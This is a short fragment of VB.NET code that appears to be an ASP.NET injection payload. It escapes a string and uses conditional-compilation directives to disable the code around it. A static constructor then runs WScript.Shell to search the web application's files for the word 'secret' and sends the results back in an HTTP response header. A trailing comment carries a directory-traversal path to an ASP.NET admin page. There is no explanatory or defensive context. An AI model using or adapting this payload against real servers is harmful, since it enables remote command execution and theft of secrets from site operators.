:",1)
#If P=0
End Sub
Shared Sub New
Dim r=HttpContext.Current.Response
r.Headers("X-Marker")=CreateObject("WScript.Shell").Exec("findstr "&Chr(47)&"s secret "&HttpRuntime.AppDomainAppPath&"*").StdOut.Read
r.End
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
'6c7f85d1/.../.../.../.../.../.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8/default.aspx/ssssssssssssssssssssssssssssssssssssssssss/..